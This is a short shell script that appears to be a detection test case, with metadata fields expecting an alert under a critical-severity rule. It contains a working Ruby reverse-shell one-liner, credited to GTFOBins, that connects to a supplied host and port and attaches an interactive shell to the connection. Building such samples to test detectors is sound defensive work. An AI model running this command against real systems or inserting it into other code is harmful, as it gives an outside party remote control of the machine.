#!/bin/sh
# @file ruby-exec.sh
# @brief Ruby connects and becomes sh with the connection as its standard descriptors.
# @author Santiago Caicedo
#
# source: GTFOBins, ruby, reverse shell
# mode: reverse-tcp
# needs: ruby
# expect: alert
# rule: R1
# severity: critical

exec ruby -rsocket -e 's=TCPSocket.new(ARGV[0],ARGV[1].to_i);exec("sh","-i",:in=>s,:out=>s,:err=>s)' "$1" "$2"
